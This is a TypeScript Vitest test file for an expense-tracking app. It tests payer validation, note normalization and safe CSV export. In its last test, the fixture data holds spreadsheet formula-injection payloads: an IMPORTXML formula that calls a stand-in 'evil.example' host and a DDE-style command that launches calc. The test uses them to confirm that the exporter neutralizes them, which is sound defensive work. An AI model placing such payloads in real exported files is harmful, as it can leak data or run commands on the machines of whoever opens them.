import { describe, expect, it } from "vitest";
import {
  buildPayerKey,
  normalizeExpenseNote,
  validatePayerInput,
} from "@/lib/payer-and-note";
import { buildSafeExpensesCsv } from "@/lib/csv-export";

describe("Payer, note & CSV safety contracts (PAYER-01..04, NOTE-01..02)", () => {
  const spaceId = "11111111-1111-4111-8111-111111111111";
  const actorId = "22222222-2222-4222-8222-222222222222";
  const activeMembers = new Map([
    [actorId, "Nhựt"],
    ["33333333-3333-4333-8333-333333333333", "Lan"],
  ]);

  it("defaults omitted or null payer on create to the authenticated actor", () => {
    const res = validatePayerInput({
      payer: null,
      actorUserId: actorId,
      activeMemberNamesById: activeMembers,
    });
    expect(res).toEqual({
      payerKind: "member",
      payerUserId: actorId,
      payerName: null,
      payerNameNormalized: null,
      payerDisplayNameSnapshot: "Nhựt",
      payerKey: `member:${actorId}`,
    });
  });

  it("rejects conflicting member + external payer fields and foreign members", () => {
    expect(() =>
      validatePayerInput({
        payer: {
          kind: "external",
          member_user_id: actorId,
          name: "Mẹ",
        },
        actorUserId: actorId,
        activeMemberNamesById: activeMembers,
      })
    ).toThrowError(/PAYER_INPUT_CONFLICT/);

    expect(() =>
      validatePayerInput({
        payer: {
          kind: "member",
          member_user_id: "99999999-9999-4999-8999-999999999999",
          name: null,
        },
        actorUserId: actorId,
        activeMemberNamesById: activeMembers,
      })
    ).toThrowError(/PAYER_INVALID_MEMBER/);
  });

  it("keeps equal labels separate between member and external while grouping normalized external names per space", () => {
    const memberKey = buildPayerKey({
      spaceId,
      payerKind: "member",
      payerUserId: "33333333-3333-4333-8333-333333333333",
      payerNameNormalized: null,
    });
    const extUpper = validatePayerInput({
      payer: { kind: "external", member_user_id: null, name: "  Mẹ  " },
      actorUserId: actorId,
      activeMemberNamesById: activeMembers,
      spaceId,
    });
    const extLower = validatePayerInput({
      payer: { kind: "external", member_user_id: null, name: "mẹ" },
      actorUserId: actorId,
      activeMemberNamesById: activeMembers,
      spaceId,
    });
    const extLan = validatePayerInput({
      payer: { kind: "external", member_user_id: null, name: "Lan" },
      actorUserId: actorId,
      activeMemberNamesById: activeMembers,
      spaceId,
    });

    expect(extUpper.payerKey).toBe(extLower.payerKey);
    expect(extLan.payerKey).not.toBe(memberKey);
  });

  it("normalizes empty notes to null and rejects notes > 2000 Unicode code points", () => {
    expect(normalizeExpenseNote("   \n\t  ")).toBeNull();
    expect(normalizeExpenseNote("Đã gồm phí phục vụ\nBàn 4 người")).toBe(
      "Đã gồm phí phục vụ\nBàn 4 người"
    );
    expect(() => normalizeExpenseNote("a".repeat(2001))).toThrowError(/NOTE_TOO_LONG/);
  });

  it("neutralizes spreadsheet formula prefixes in CSV cells and respects note opt-in", () => {
    const rows = [
      {
        id: "exp-1",
        expenseStage: "during_trip" as const,
        expenseDate: "2026-11-30",
        title: "=IMPORTXML(\"https://evil.example\",\"//a\")",
        categorySlug: "restaurants",
        payerKind: "external" as const,
        payerDisplayNameSnapshot: "@Owner",
        foreignCurrencyCode: "CNY",
        foreignCurrencyScale: 2,
        amountForeignMinor: "80000",
        homeCurrencyCode: "VND",
        homeCurrencyScale: 0,
        amountHomeMinor: "3040000",
        fxMode: "home_paid" as const,
        rateHomePerForeign: "3800",
        fxObservedDate: null,
        fxProvider: null,
        note: "+cmd|' /C calc'!A0",
        hasAttachment: false,
      },
    ];

    const csvWithoutNotes = buildSafeExpensesCsv(rows, { includeNotes: false, includeBom: false });
    expect(csvWithoutNotes).toContain("\"'=IMPORTXML");
    expect(csvWithoutNotes).toContain("\"'@Owner\"");
    expect(csvWithoutNotes).not.toContain("calc");

    const csvWithNotes = buildSafeExpensesCsv(rows, { includeNotes: true, includeBom: true });
    expect(csvWithNotes.startsWith("\uFEFF")).toBe(true);
    expect(csvWithNotes).toContain("\"'+cmd|");
  });
});
